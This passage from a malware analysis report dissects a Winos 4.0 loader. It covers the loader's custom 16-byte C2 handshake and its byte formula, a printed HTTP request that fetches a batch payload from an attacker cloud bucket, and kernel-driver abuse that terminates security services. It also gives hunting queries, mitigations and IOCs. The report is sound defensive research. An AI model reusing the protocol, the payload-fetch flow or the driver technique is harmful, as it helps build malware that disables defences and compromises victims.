Accordingly, we fully retract any claim of keylogging, screen capture, or browser DOM inspection capabilities in this loader. Detailed disassembly offsets are documented in `technical_appendix.md`.

---

## Discovery

### Process Discovery (`T1057`)

Frida traces captured that prior to staging and elevation, `EnCRaSHreP.dll` calls an internal `CreateToolhelp32Snapshot`-based process enumeration function to check for specific security software processes—namely `avpmapp.exe`, `sophosHealth.exe`, and `bdservicehost.exe` (all of which returned `0` on FLARE-VM). Decryption of `.rdata` strings also uncovered two additional security process names in the static check table: `avp.exe` and `arwsrvc.exe`.

This check is noteworthy for analysts because it confirms the loader performs security-product reconnaissance prior to or alongside preparing its BYOVD module; nevertheless, `SecurityHealthService.exe` and `SecurityHealthSystray.exe` remained active termination targets for `RCFlCtrl.sys` even though none of those third-party AV products were installed.

---

## Command and Control

### Non-Application Layer Protocol (`T1095`) — Connection Attempts to `shjwnq[.]cc`

Beginning at `03:01:21.749 UTC` (`T+22.17 s`, PCAP Frame #1362), `ts_submit_job_with_try.exe` (PID 7412) performed DNS resolution for **`shjwnq[.]cc`** (redirected by FakeNet-NG to `192.0.2.123`) and 329 milliseconds later (`03:01:22.078 UTC`, `T+22.50 s`, Frame #1370) began transmitting a custom binary handshake packet of exactly 16 bytes, alternating between ports `TCP/80` and `TCP/443`.

Over `TCP/443`, the loader did not initiate a TLS handshake, instead sending the exact same 16-byte binary structure.

```text
Frame #1370 (10:01:22.078 WIB, TCP/80,  16B): 10 00 00 00  da c7 02 00  60 f0 3a ce 0d 00 14 10
Frame #1470 (10:01:33.359 WIB, TCP/443, 16B): 10 00 00 00  29 f4 02 00  73 c5 43 2a fe 00 5b 5f
Frame #1486 (10:01:34.656 WIB, TCP/80,  16B): 10 00 00 00  1b f9 02 00  b0 07 9a 98 cc 00 55 51
                                              [len=0x10]   [tick32]     [nonce/XOR; b[13]=0x00]
```

Static analysis of the **HP-Socket** networking library inside `EnCRaSHreP.dll` (`0x10002280` and `0x10009d30`) verified the exact mathematical layout of this 16-byte packet across all 138 PCAP frames: bytes `0..3` encode packet length `0x10` (little-endian), bytes `4..7` carry `tick = GetTickCount()`, byte `12` equals `0xD7 ^ (tick & 0xFF)`, **byte `13` is always `0x00`**, byte `14` equals `0x04 ^ ((tick + 0x36) & 0xFF)`, and byte `15` equals `(tick + 0x36) & 0xFF` (Figure 6).

In addition to the active TCP transport, the binary also includes a static HP-Socket UDP/ARQ client implementation (magic `0xbb4f`, `0x1000b930`) for the disabled tertiary slot `t3:0` (`p3:127.0.0.1:450`) in this campaign's configuration.

![Figure 6: Structure of the 16-byte packet sent to the C2 server](figures/fig06_paket_c2.png)

*Figure 6: Structure of the 16-byte packet across three Run-3 PCAP frames (WIB time). Drawn from the raw byte values in the PCAP.*

This formula can be verified directly. By inputting the tick values from the three frames, PowerShell reproduces bytes 12, 14, and 15 matching the captured packet payload (Figure 7).

![Figure 7: Packet formula calculation in PowerShell](figures/fig07_rumus_paket.png)

*Figure 7: Screenshot of the packet formula calculation in PowerShell. The output matches the bytes shown in Figure 6.*

A re-audit corrected the traffic figure previously misstated as "291 C2 connections":
- **Sysmon Event ID 3 (291 total events for PID 7412):** Consisted of **145 UDP/53 DNS requests** to the local FakeNet instance and **146 outbound TCP connections** (`73` to port 80 and `73` to port 443). Excluding 2 HTTPS connections to Alibaba Cloud OSS and 1 HTTP certificate-check connection to `ctldl.windowsupdate.com`, the actual number of outbound TCP connection attempts to `shjwnq[.]cc` was **143**.
- **Run-3 PCAP (original outbound side `192.168.153.128 -> 192.0.2.123`):** Recorded **138 16-byte binary frames** (`69` on port 80 and `69` on port 443; appearing as 275 frames when WinDivert loopback reflections are included) before packet capture was stopped. The delta in `GetTickCount()` between the first frame (`182,234 ms`) and the last (`785,192 ms`) was **602.96 seconds (10.05 minutes)**. Inter-frame intervals fell into 94 short gaps (mean 1.30 seconds) and 43 long inter-cycle gaps (mean 11.19 seconds).
- **Absence of genuine C2 responses:** All connections were answered by FakeNet-NG, so no live two-way C2 communication was observed; the captured telemetry reflects repeated outbound connection attempts by the loader.

### Ingress Tool Transfer (`T1105`) — Attempted Download of `hdsnjksdn.bat`

At `03:02:20.859 UTC` (`T+81.28 s`, PCAP Frames #2073 and #2081), PID 7412 invoked `URLDownloadToFileW` to retrieve a batch script from an Alibaba Cloud OSS bucket in the Tokyo region:

```http
GET /hdsnjksdn.bat HTTP/1.1
User-Agent: Mozilla/4.0 (compatible; MSIE 7.0; Windows NT 10.0; WOW64; Trident/7.0; .NET4.0C; .NET4.0E; .NET CLR 2.0.50727; .NET CLR 3.0.30729; .NET CLR 3.5.30729)
Host: sharenlaona147258[.]oss-ap-northeast-1[.]aliyuncs[.]com
```

The loader copied the downloaded file from the IE cache (`hdsnjksdn[1].bat`) to `%TEMP%\~<32-digit>.Bat` and executed it via `cmd.exe /c` four times (`T+82.99 s`, `T+143.15 s`, `T+203.37 s`, and `T+264.34 s`).

However, auditing Process Monitor and Sysmon Event ID 23 confirmed that all four `.Bat` files were exactly **1,447 bytes** with hash `SHA-256: fe4b63ad9f486b7664c240397ccdee91fabf15df5ccd39b80b0eeaa6a47b86e4`, matching bit-for-bit the default FakeNet-NG HTML response body (`<html><head><title>FakeNet-NG</title>...`).

Accordingly, the genuine Stage-3 payload `hdsnjksdn.bat` was never retrieved or executed in the lab.

---

## Impact

### Forced Termination of System Security Services

The concrete impact directly observed on the test host was the weakening of operating system security controls from kernel mode: through the vulnerable driver `RCFlCtrl.sys` loaded into Ring-0, the loader repeatedly terminated `SecurityHealthSystray.exe` (once) and `SecurityHealthService.exe` (four consecutive times as the Service Control Manager restarted it). In isolated Run-5 testing, the second driver `ardrv.sys` was also confirmed to load automatically into Ring-0 and terminate two decoy processes named after Avast components (`aswEngSrv.exe` and `AFWSERV.exe`).

Those two Windows processes handle the Windows Security interface and health status, not the Defender scanning engine (`MsMpEng.exe`). The decrypted target list shows that the same termination capability is prepared for the Defender engine and third-party antivirus/EDR products, although its effectiveness against self-protected products was not tested in this lab.

### No Local Access to WhatsApp or Browser Data During Offline Testing

We planted 14 decoy files simulating WhatsApp Web/Desktop sessions, browser profiles (Chrome, Edge, Firefox), and user documents in the test environment. The post-Run-3 verification script checked hashes for 8 paths: 7 files were confirmed intact (`INTACT`) and 1 file (`Chrome\Local Storage\leveldb\000003.log`) was reported `MISSING` — however, the same Chrome file was also `MISSING` in Run-1 and Run-2 when the malware exited within 2.4 seconds, and showed zero activity in Run-3 Process Monitor logs, confirming that its removal resulted from normal Chrome startup log rotation.

The remaining six decoy paths were not included in the collection script's hash-check list.

Because unchanged file hashes alone do not prove that a file was never read, we audited all 7,954,951 rows of the Run-3 Process Monitor log for every filesystem operation (`CreateFile`, `ReadFile`, `QueryDirectory`, `QueryOpen`, `WriteFile`) performed by any malware process (`PID 3300, 4376, 7412, 7364, 7608, 8028, 6764, 2704, 6536`).

The result was **zero access** to all 14 decoy paths as well as the Chrome, Edge, Firefox, WhatsApp Electron, WhatsApp UWP, Desktop, Documents, and Downloads directories (the only related access was a normal `desktop.ini` read by `DllHost.exe` during standard Windows COM initialization).

Therefore, no autonomous local theft of WhatsApp data occurred at this loader stage during offline execution.

---

## What This Means for Victims

For individuals and organizations that receive and open disk image files of this type on Windows systems, the investigation supports five practical conclusions that should be understood in proportion to the evidence:

1. **Initial compromise targets Windows exclusively, but reaches the kernel layer:** All analyzed binaries are Windows x86/x64 executables and kernel drivers, so Linux and macOS hosts are not affected by the payloads inside this `.img` container (noting that the contents of the remote `hdsnjksdn.bat` script were never obtained).

   On Windows, a single double-click is sufficient for the loader to elevate to High Integrity without a UAC prompt and load vulnerable kernel drivers (`RCFlCtrl.sys`, and conditionally `ardrv.sys`) that were confirmed to terminate Windows Security components and are prepared to target third-party antivirus/EDR processes.
2. **No WhatsApp theft offline does not mean WhatsApp accounts are safe on an internet-connected host:** In isolated testing, the loader did not read any of the 14 WhatsApp or browser decoy files, and earlier claims of an embedded keylogger or DOM scraper were disproven (originating from standard MFC library code). However, this loader is designed as a modular entry point to pull follow-on scripts from Alibaba Cloud OSS and connect to the C2 domain `shjwnq[.]cc`.

   If executed on an internet-connected machine, an operator who already holds High Integrity privileges and Ring-0 process-termination capabilities can deploy WhatsApp Web session-stealing modules, browser cookie stealers, or remote access tools (RAT/RMM) at any time once C2 connectivity is established.
3. **Lack of auto-start persistence at the loader stage does not guarantee a clean system after reboot:** Although the first-stage loader did not create Run keys or Scheduled Tasks during offline testing, staging artifacts in `C:\Users\Public\@@@...` and the `RCFlCtrl`/`ardrv` kernel service registrations remain on the host, and the follow-on payloads that could not be fetched in the lab would very likely establish persistence (such as an RMM agent or Winos 4.0 Registry entries) on an online system.
4. **Logging out of WhatsApp alone is insufficient until the host is remediated:** If a victim endpoint communicated with attacker infrastructure prior to detection, unlinking devices (*Linked Devices*) on the mobile phone before removing the loader, kernel driver services, and any follow-on tools provides only temporary relief, as persistent remote access can capture new sessions the next time the victim signs in.
5. **Risk extends across all browser-authenticated accounts and business contacts:** If follow-on stages deploy browser session stealers consistent with APAC WhatsApp account-theft campaigns, exposure can extend beyond WhatsApp to corporate email, banking portals, and cloud services, while hijacked WhatsApp accounts risk being abused to distribute similar lures to customers and business partners.

---

## Attribution and Analytic Confidence

To avoid conflating software identification with threat-actor attribution, we separate our assessment into three distinct layers:

- **Malware family / framework — Winos 4.0 (frequently tracked alongside ValleyRAT) [High Confidence]:** This assessment rests on multi-layered evidence from both code analysis and the fully decrypted configuration. The `msedge_200_percent` symbol embeds the configuration key schema documented in public Winos 4.0 / ValleyRAT analyses [7][8][9] (`A1/o1/t1`, `S2/o2/t2`, `p3/o3/t3`, `dd`, `cl`, `fz:默认`, `bb:12170230`, `bz:2026.12.17`, `jp/bh/ll/dl/sh/kl/bd`), combined with functions `0x1001fdc0` (`HKCU\Console\0` shellcode cache) and `0x1001f8e0` (`FaCai2024` stack marker + 4,768-byte `IpDates_i4` value written under `HKLM\SOFTWARE`), Evernote DLL side-loading, VMProtect obfuscation, dual-driver BYOVD, and the 16-byte HP-Socket TCP protocol.

  Storage under `HKCU\Console\0` [7][8] and the `FaCai2024` marker [11] are also documented in public reporting on ValleyRAT. The exact value name `IpDates_i4` was not found in public literature; only closely related names such as `IpDates_info` and `IpDates_sun` have been reported [8][11].
- **Threat actor group — Silver Fox cluster [Low Confidence / Not Definitively Attributed]:** Although many public reports associate Winos 4.0 / ValleyRAT usage with the threat cluster tracked as Silver Fox (or Void Arachne), the ValleyRAT builder has circulated publicly since at least March 2025, meaning tool usage alone is no longer sufficient to attribute an intrusion to a single group [10].

  Without live C2 infrastructure telemetry, command-server overlap, or post-exploitation operator artifacts, we do not definitively attribute this incident to a single named threat group.
- **Language indicators and regional targeting [Contextual Signals]:** The Chinese-character VMProtect section name (`.添加`), the default group `fz:默认`, and the pinyin-formatted OSS bucket name (`sharenlaona147258`) indicate a Chinese-speaking development environment, though they are insufficient for single-group attribution.

  Notably, the `RCFlCtrl.sys` target list (`0x1015cea0`) explicitly includes **Smadav** (a popular Indonesian local antivirus) alongside global enterprise EDRs and Korean/Chinese AV products, which aligns contextually with Southeast Asian / Indonesian victim targeting via the reported WhatsApp delivery vector.

### Relationship to Acronis TRU Research (WA Extractor and WA Sync)

We compared the findings of this case directly against the December 17, 2026 Acronis Threat Research Unit report (*"WA Extractor and WA Sync: Inside a large-scale WhatsApp account-theft operation in APAC"*), which documented a large-scale WhatsApp account-theft operation in Southeast Asia using business lures, rogue ManageEngine agents, and auxiliary disk-image / Winos 4.0 infection paths.

| Comparison Aspect | Findings in This Case | Acronis TRU Report (Dec 17, 2026) | Match Status |
|---|---|---|---|
| Delivery vector | Reportedly received via WhatsApp as a `.img` container | Business lures via WhatsApp (`.exe`, `.zip`/`.vbs`, and `.img` containing legitimate binary + DLL side-loading) | **Matches general pattern** |
| Privilege escalation | `CMSTPLUA` (`{3E5FC7F9-...}`) UAC bypass with no prompt | ManageEngine route uses repeated UAC prompts; DLL side-loading route noted as using UAC bypass | **Matches side-loading route** |
| Loader family | **Winos 4.0 / ValleyRAT** loader (`FaCai2024`, `IpDates_i4`) with hard expiration date (`2026-12-21`) | Subset of DLL side-loading loaders execute the **Winos 4.0** framework; operator tools include hard expiration dates | **Matches tooling pattern** |
| Cloud hosting & naming | Alibaba Cloud OSS Tokyo region (`ap-northeast-1`), pinyin bucket `sharenlaona147258` | Alibaba Cloud OSS (Hong Kong, Kuala Lumpur, Bangkok), Tencent COS, Volcano Engine; pinyin naming (`dabao`, `shangchuan`) | **Partial match** (different region & bucket) |
| Infrastructure & hashes | `shjwnq[.]cc`, `sharenlaona147258[.]oss-ap-northeast-1[.]aliyuncs[.]com`, SHA-256 `fae6e33b...` / `7a22cf08...` | ~50 ManageEngine servers, `gooddowning[.]com`, `12shu20.oss-cn-hongkong...`, `esgo[.]top`, etc. (`shjwnq[.]cc` not mentioned) | **No match (0 IOC overlap)** |
| Post-access mechanism & WhatsApp theft | **Active dual Ring-0 BYOVD (`RCFlCtrl.sys` in Run-3/4/5 & `ardrv.sys` in Run-5)**; no ManageEngine agent, WA Extractor, or WA Sync; 0 local access to WhatsApp data | Rogue ManageEngine Endpoint Central agent + manual execution of **WA Extractor** (`wuauclt.exe`) and **WA Sync** (`WSBackup`/`WsSync`) copying WhatsApp sessions & all browser cookies | **No match on observed components** |

Comparison conclusion: similarities in the WhatsApp delivery channel, `.img` containerization, DLL side-loading, hard expiration date, Winos 4.0 usage, and Alibaba Cloud OSS hosting place this sample within an adjacent APAC threat ecosystem, but **the complete absence of overlapping hashes, domains, buckets, or ManageEngine/WA Extractor/WA Sync components means this case is not proven to be conducted by the same operator**.

### Analytical Gaps

- The actual contents of `hdsnjksdn.bat` hosted on the Alibaba Cloud OSS bucket and any Stage-4 commands or shellcode served by `shjwnq[.]cc` when directly reachable.
- The exact purpose of the three high-entropy files (`.inf`, `.cfg`, `.doc`) inside the hidden directory `a1c169ec-c5ac-44be-873b-36e82d3e955f` (never accessed during Run-3 and not decrypted by either loader RC4 key or the `QT5` keystream).
- Forensic provenance of the initial WhatsApp message delivering the `.img` file (sender, receipt timestamp, and conversation context/links).

---

## Timeline and Diamond Model

The complete Run-3 event sequence, reconciled using absolute `System.TimeCreated` timestamps, PCAP `frame.time`, and `GetTickCount()` values, is presented in Figure 8, while the relationship between adversary, capability, infrastructure, and victim is summarized in the Diamond Model in Figure 9.

![Figure 8: Run-3 timeline](figures/fig08_linimasa.png)

*Figure 8: Run-3 timeline, with T0 = 2026-12-18 03:00:59.581 UTC. Red highlights driver loading and security service termination.*

![Figure 9: Diamond Model of the Winos 4.0 loader case](figures/fig09_diamond_model.png)

*Figure 9: Diamond Model for this case. Dashed box borders indicate unattributed or unconfirmed elements.*

---

## Threat Hunting

The following five hunting hypotheses are derived from behaviors observed in this intrusion chain. The "Results in this case" entries reflect telemetry from Run-3 Sysmon logs, System logs, and PCAP captures. The SPL, KQL, and Lucene queries themselves were not executed against live SIEM platforms; adjust index and field names and validate them in your environment before operational deployment.

### 1. Vulnerable Kernel Driver Loaded from `%TEMP%` or Without a `.sys` Extension
- **What to hunt for:** New kernel driver service installations (`System EID 7045`) or driver load events (`Sysmon EID 6`) pointing to a user temporary directory (`\AppData\Local\Temp\`), files lacking a `.sys` extension, or matching the hash/imphash of `RCFlCtrl.sys` and `ardrv.sys`.
- **Query (Splunk SPL):**
```spl
(index=wineventlog EventCode=7045 ServiceType="kernel mode driver" (ServiceName IN ("RCFlCtrl","ardrv") OR (ImagePath="*\\AppData\\Local\\Temp\\*" NOT ImagePath="*.sys")))
OR (index=sysmon EventCode=6 (Hashes IN ("*04BDCD0C70FB07E1C551BE3078CF0E82CF53DD4DBA3752B74E5DB4A715933D16*","*6B208CE68BA3F6C788BD89BA677EBF1C2407A55F9F43A42EA7207635634BAF66*") OR (ImageLoaded="*\\AppData\\Local\\Temp\\*" NOT ImageLoaded="*.sys")))
| table _time host EventCode ServiceName ImagePath ImageLoaded Signature Hashes
```
- **Results in this case:** Identified 2 critical events — `System EID 7045` (`03:01:15.921 UTC`, service `RCFlCtrl` pointing to `...\Temp\661838338283776588488592`) and `Sysmon EID 6` (`03:01:15.937 UTC`, Ring-0 load signed by `SGA Solutions Co.,Ltd.`), with zero false positives on `WinDivert64.sys` or `PROCMON24.SYS` (both carry the `.sys` extension).

### 2. Repeated Termination of Windows Security Services via `DeviceIoControl`
- **What to hunt for:** Process access events (`Sysmon EID 10`) with `GrantedAccess=0x00000001` targeting `SecurityHealthService.exe` or EDR/AV processes followed by unexpected service crashes (`System EID 7031`/`7034`), especially when `CallTrace` originates from a non-system binary in `C:\Users\Public\`.
- **Query (Splunk SPL):**
```spl
(index=sysmon EventCode=10 GrantedAccess IN ("0x1","0x00000001")
  TargetImage IN ("*\\SecurityHealthService.exe","*\\SecurityHealthSystray.exe","*\\MsMpEng.exe")
  (SourceImage="C:\\Users\\Public\\*" OR SourceImage="*\\AppData\\Local\\Temp\\*"))
OR (index=wineventlog EventCode IN (7031,7034) "Windows Security Service")
| table _time host EventCode SourceImage TargetImage GrantedAccess CallTrace Message
```
- **Results in this case:** Across Run-3 Sysmon/System telemetry, this correlation captured all 5 `0x00000001` access events by `ts_submit_job_with_try.exe` (PID 7412) showing the `DeviceIoControl` call chain, along with 4 consecutive terminations of `Windows Security Service` (`EID 7031` x2 and `EID 7034` x2).

### 3. CMSTPLUA UAC Bypass Spawning Binaries from `C:\Users\Public\` and `rundll32.exe` Proxy Execution
- **What to hunt for:** `DllHost.exe` invoked with CLSID `{3E5FC7F9-9A51-4367-9063-A120244FBEC7}` spawning child processes from `C:\Users\Public\`, or `SysWOW64\rundll32.exe` loading a DLL from `C:\Users\Public\` with a browser-update-masquerading export (`_MicrosoftEdgeUpdateCore@16`).
- **Query (Microsoft Defender XDR KQL):**
```kql
DeviceProcessEvents
| where Timestamp > ago(30d)
| where (InitiatingProcessFileName =~ "dllhost.exe" and InitiatingProcessCommandLine has "{3E5FC7F9-9A51-4367-9063-A120244FBEC7}" and FolderPath startswith "C:\\Users\\Public\\")
   or (FileName =~ "rundll32.exe" and ProcessCommandLine has_all ("C:\\Users\\Public\\", "_MicrosoftEdgeUpdateCore@16"))
| project Timestamp, DeviceName, AccountName, InitiatingProcessFileName, InitiatingProcessCommandLine, FileName, ProcessCommandLine, SHA256
```
- **Results in this case:** Captured both the elevated launch of `ts_submit_job_with_try.exe` (PID 7412, `03:01:03.090 UTC`) and `SysWOW64\rundll32.exe` (PID 7608, `03:01:20.701 UTC`) with zero false positives.

### 4. Unsigned DLL Side-Loading and `.Qt5Xml` / `~*.Bat` Staging
- **What to hunt for:** Loading of an unsigned `encrashrep.dll` (`Sysmon EID 7`), creation of `.Qt5Xml` files in `%TEMP%` by processes running from `C:\Users\Public\`, or `cmd.exe /c` execution of `%TEMP%\~<digits>.Bat`.
- **Query (Lucene / Elastic):**
```text
(event.code:"7" AND file.path:*encrashrep.dll AND file.code_signature.exists:false)
OR (event.code:"11" AND (file.path:*\\AppData\\Local\\Temp\\*.Qt5Xml OR file.path:C\:\\Users\\Public\\@@@*))
OR (event.code:"1" AND process.parent.executable:C\:\\Users\\Public\\@@@* AND process.name:cmd.exe AND process.command_line:*.Bat*)
```
- **Results in this case:** Detected all 3 unsigned `EnCRaSHreP.dll` loads (PIDs 3300, 7412, 7608), 4 staging file creations (`.Qt5Xml` and `C:\Users\Public\@@@...`), and 4 `cmd.exe /c ~*.Bat` executions.

### 5. Non-HTTP/Non-TLS Binary Traffic on Ports 80/443 and `.bat` Downloads from Cloud OSS
- **What to hunt for:** DNS queries to `shjwnq[.]cc` or unsanctioned Alibaba Cloud OSS buckets, as well as outbound TCP flows on ports 80/443 with exactly 16 client-side bytes that do not parse as HTTP or TLS.
- **Query (Splunk SPL / Zeek; remove defanging brackets from domains before running):**
```spl
(index=zeek sourcetype=zeek:dns query IN ("shjwnq[.]cc", "sharenlaona147258[.]oss-ap-northeast-1[.]aliyuncs[.]com"))
OR (index=zeek sourcetype=zeek:conn proto=tcp id.resp_p IN (80,443) orig_bytes=16 (service="-" OR NOT service=*))
| fillnull value="-" query
| stats count min(_time) as first_seen max(_time) as last_seen by id.orig_h id.resp_h id.resp_p query
```
- **Results in this case:** The Run-3 PCAP contained 138 DNS queries for `shjwnq[.]cc`, 1 DNS query and 2 TLS SNI handshakes to `sharenlaona147258[.]oss-ap-northeast-1[.]aliyuncs[.]com`, and 138 outbound 16-byte binary frames (`69` on port 80, `69` on port 443) directed to the sinkhole address.

---

## Mitigations

### Reduce Exposure

- **Effectively block disk image (`.iso`/`.img`) mounting on Windows:** Do not rely on `NoDriveTypeAutoRun`, as that setting only controls AutoRun/AutoPlay after media is mounted and does not prevent users from mounting `.img` files. Deploy both of the following controls together via Group Policy:
  1. Under *Computer Configuration -> Administrative Templates -> System -> Device Installation -> Device Installation Restrictions -> Prevent installation of devices that match any of these device IDs*, add the hardware ID `SCSI\CdRomMsft____Virtual_DVD-ROM_`.
  2. Create an empty string (`REG_SZ`) value named `ProgrammaticAccessOnly` under `HKEY_CLASSES_ROOT\Windows.IsoFile\shell\mount` (or deploy via GPO Preferences under `HKLM\Software\Classes\Windows.IsoFile\shell\mount`) to disable double-click mounting and the *Mount* context menu entry.
- **Deploy custom WDAC / App Control for Business block rules for both BYOVD drivers:** Because direct inspection of Microsoft's official `DriverPolicy_Enforced.xml` (`VersionEx 10.0.29545.0`) showed that **neither `RCFlCtrl.sys` nor `ardrv.sys` is included in the default Microsoft blocklist**, enable HVCI (*Memory Integrity*) **and** add custom WDAC *Deny* rules using their SHA-256 Authentihashes (`7a91bee028b7db8d24a406115c973a3d05e8403d8dda50293a802f5e7610ae97` for `RCFlCtrl.sys` and `40d9ef785f8363522bd79f70b03c30f8e82902860b3d40cebff42f95130c8cd4` for `ardrv.sys`), or integrate the community LOLDrivers block policy.
- **Restrict execution from public directories and block associated infrastructure:** Enforce AppLocker/WDAC policies prohibiting binary execution from `C:\Users\Public\` and `%TEMP%`, and block DNS resolution and outbound egress to `shjwnq[.]cc` and `sharenlaona147258[.]oss-ap-northeast-1[.]aliyuncs[.]com` at DNS firewalls and web proxies.
- **User awareness and messaging attachment hygiene:** Train users that legitimate business documents delivered via WhatsApp never arrive as `.img`, `.iso`, `.exe`, or `.vbs` files; ensure Windows endpoints are patched past November 2022 (`KB5019959` or later) so Mark-of-the-Web (MotW) propagation from disk images remains enforced.

### Check for Compromise

- Inspect hosts for hidden directories prefixed with `@@@` under `C:\Users\Public\`, extensionless numeric files in `%TEMP%`, and unrecognized kernel driver services via `sc.exe query type= driver state= all` (specifically `RCFlCtrl` or `ardrv`).
- Audit `System` logs for Event ID `7045` (kernel driver service installed from `%TEMP%`), Event ID `7031`/`7034` (unexpected termination of `Windows Security Service` or EDR services), and `Sysmon` logs for Event IDs `6`, `7`, `1`, and `22`.
- Check for the `IpDates_i4` value under `HKLM\SOFTWARE`, the `HKCU\Console\0` key, the `HKCU\Software\Classes\ms-settings` key, and any unauthorized RMM agents (such as ManageEngine or MeshCentral) if the endpoint had internet connectivity after execution.

### Actions if Confirmed

Execute containment and recovery steps in sequence so the adversary cannot re-harvest fresh sessions while remediation is underway:

1. **Isolate the host and preserve evidence:** Network-isolate the endpoint via EDR containment, export EVTX logs (`Sysmon`, `System`, `Security`, `PowerShell`), and acquire memory dumps of suspicious processes running from `C:\Users\Public\` and `SysWOW64\rundll32.exe`.
2. **Complete eradication prior to account rotation:** Terminate the main staged binary and its paired `rundll32.exe` process simultaneously so the bidirectional *mutual watchdog* cannot respawn either process. Stop and delete the `RCFlCtrl` kernel service (and `ardrv` if present), then reboot — loaded kernel drivers are only fully cleared from memory after a restart. Consider a full host *re-image* if outbound internet communication occurred.

   Remove `C:\Users\Public\@@@*` directories, `%TEMP%\*.Qt5Xml`, `%TEMP%\~*.Bat`, dropped driver files in `%TEMP%`, and any additional persistence mechanisms or RMM tools discovered.
3. **Revoke all linked WhatsApp sessions:** Once the endpoint is isolated or fully remediated, open WhatsApp on the victim's mobile device (`Settings -> Linked Devices`) and log out all linked devices.
4. **Rotate credentials and notify contacts:** Change passwords stored in browsers on the affected machine, terminate active email/cloud/banking sessions, and notify contacts or business partners if there is any indication the WhatsApp account was abused during the exposure window.

---

## Indicators

### Atomic Indicators

| Type | Value (Defanged) | Context | Status |
|---|---|---|---|
| `domain` | `shjwnq[.]cc` | Target domain for 16-byte binary C2 on TCP/80 & TCP/443 (connection attempts; answered by sinkhole) | Observed |
| `domain` | `sharenlaona147258[.]oss-ap-northeast-1[.]aliyuncs[.]com` | Tokyo-region Alibaba Cloud OSS bucket targeted for Stage-3 download (answered by sinkhole) | Observed |
| `url` | `hxxps://sharenlaona147258[.]oss-ap-northeast-1[.]aliyuncs[.]com/hdsnjksdn.bat` | Batch script download URL invoked via `URLDownloadToFileW` (genuine payload not retrieved) | Observed |
| `mutex` | `0BC1702EDC5B24D8C9A` | Primary Stage-1/Stage-2 process mutex (reverse of the configuration RC4 key `A9C8D42B5CDE2071CB0`) | Observed |
| `mutex` | `9F876116259BF0CB24A` | Watchdog process mutex for `rundll32.exe _MicrosoftEdgeUpdateCore@16` | Observed |
| `service_name` | `RCFlCtrl` | Primary kernel driver service (`System EID 7045`, Run-3/4/5) | Observed |
| `service_name` | `ardrv` | Conditional secondary kernel driver service for Avast/AVG/Norton/SEP targets (Run-5) | Observed |
| `path` | `C:\Users\Public\@@@*\ENCrAsHReP.Dll` | Malicious DLL copy with randomized casing (`mt19937`) in a *Hidden+ReadOnly* directory | Observed |
| `path` | `C:\Users\Public\@@@*\<random>.exe` | Legitimate Evernote binary copy renamed randomly per run (Run-3: `ts_submit_job_with_try.exe`; Run-4/5A: `CFDictionary.GetBoolean.exe`) | Observed |
| `path` | `%TEMP%\*.Qt5Xml` | Temporary staging file created prior to BYOVD driver decryption | Observed |
| `path` | `%TEMP%\<24-digit-numeric>` | `RCFlCtrl.sys` / `ardrv.sys` driver dropped without `.sys` extension (Run-3 example: `661838338283776588488592`) | Observed |
| `path` | `%TEMP%\~<32-digit>.Bat` | Temporary batch file executed via `cmd.exe /c` every ~60 seconds | Observed |
| `registry_value` | `HKLM\SOFTWARE` (value `IpDates_i4`) | Winos 4.0 `REG_BINARY` configuration value (`FaCai2024`, 4,768 B); not written in Run-3/4/5 | Static |
| `registry_key` | `HKCU\Console\0` | Stage-4 shellcode cache key (`REG_BINARY`, `0x1001fdc0`); not written in Run-3/4/5 | Static |
| `registry_key` | `HKCU\Software\Classes\ms-settings\shell\open\command` | Fallback `ComputerDefaults.exe` UAC bypass path; not written in Run-3 | Static |

### Computed Indicators

| File and Context | Hash | Status |
|---|---|---|
| `32-PAN-JJHWG6500Z_A9C8D42B_3692.img`<br>UDF/ISO 9660 container (4,063,232 B; campaign tag `A9C8D42B`) | SHA-256<br>`fae6e33bf9d9e2f8c07bd2864970c3816704189747774a39b7ea1a5f4e347ea0`<br>MD5<br>`238ee853172a5d4137af29a648250426` | Observed |
| `JJHWG6500Z.exe` (randomized staged `.exe`)<br>Legitimate Evernote binary (`EvernoteTray.exe` v6.9.7.6770) | SHA-256<br>`22e6e483b3727c52d1a03a858f577bb58b92731a1e0c60a715db72a7813f1c08`<br>MD5<br>`61498b958ee603c09c79180692dbb409`<br>Imphash<br>`ab5537b8e08ed5b26609beeb03333d30` | Observed |
| `EnCRaSHreP.dll`<br>Unsigned malicious loader (VMProtect) | SHA-256<br>`7a22cf082edb61f8fa6add00c5b8fabe265a41d086c110d5e6bfd4b75b7cc2db`<br>MD5<br>`e68ba3446ab7c019080c6fa510069326`<br>Imphash<br>`2f8c3057bce40aceb9798003a06a72aa` | Observed |
| `RCFlCtrl.sys` (`661838338283776588488592`)<br>SGA Solutions BYOVD driver loaded into Ring-0 | SHA-256<br>`04bdcd0c70fb07e1c551be3078cf0e82cf53dd4dba3752b74e5db4a715933d16`<br>MD5<br>`e53dd75097a7afbb9bdf68713d47df01`<br>Authentihash SHA-256<br>`7a91bee028b7db8d24a406115c973a3d05e8403d8dda50293a802f5e7610ae97` | Observed |
| `ardrv.sys` (`.rsrc\QT5WEBENGINECORE`)<br>Secondary OPSWAT AppRemover v4.3.31.1 BYOVD driver loaded live in Run-5 | SHA-256<br>`6b208ce68ba3f6c788bd89ba677ebf1c2407a55f9f43a42ea7207635634baf66`<br>MD5<br>`1569d08f94cca34993ae1ccb763de7d0`<br>Authentihash SHA-256<br>`40d9ef785f8363522bd79f70b03c30f8e82902860b3d40cebff42f95130c8cd4` | Observed |

*(The complete IOC list, including the three `a1c169ec-...` blobs, is available in structured format in `iocs.csv`.)*

---

## Detections

The full text of all detection rules (undefanged and deployment-ready) along with their validation logs is stored in the `detections/` directory. After validation, only ATT&CK tags and rule metadata were updated; the underlying detection logic remained unchanged. Figures 10 through 13 are PowerShell screenshots displaying those validation logs; the test runs themselves were not re-executed to capture these screenshots.

### YARA (`detections/yara_case1_winos4_evernote_byovd.yar`)
- `MAL_Winos4_Evernote_SideLoad_Loader_Dec2026`: Detects `EnCRaSHreP.dll` via the combination of decoy exports, `QT5*` resources, VMProtect section names, and `FaCai2024`/`IpDates_i4` patterns.
- `HACKTOOL_BYOVD_RCFlCtrl_Ardrv_Drivers`: Detects both x64 kernel drivers (`RCFlCtrl.sys` and `ardrv.sys`) importing `ZwTerminateProcess` and `PsLookupProcessByProcessId`.
- **Test results (`detections/yara_test_results.txt`):** Matched 3/3 target samples and produced **0 false positives across 46,162 clean Windows files** in FLARE-VM (`C:\Windows\System32`: 15,987 readable files out of 16,013 total; `C:\Program Files`: 25,036 files; `C:\Windows\SysWOW64`: 5,139 files), plus clean binary testing on the analysis host.

![Figure 10: YARA test results log](figures/fig10_hasil_yara.png)

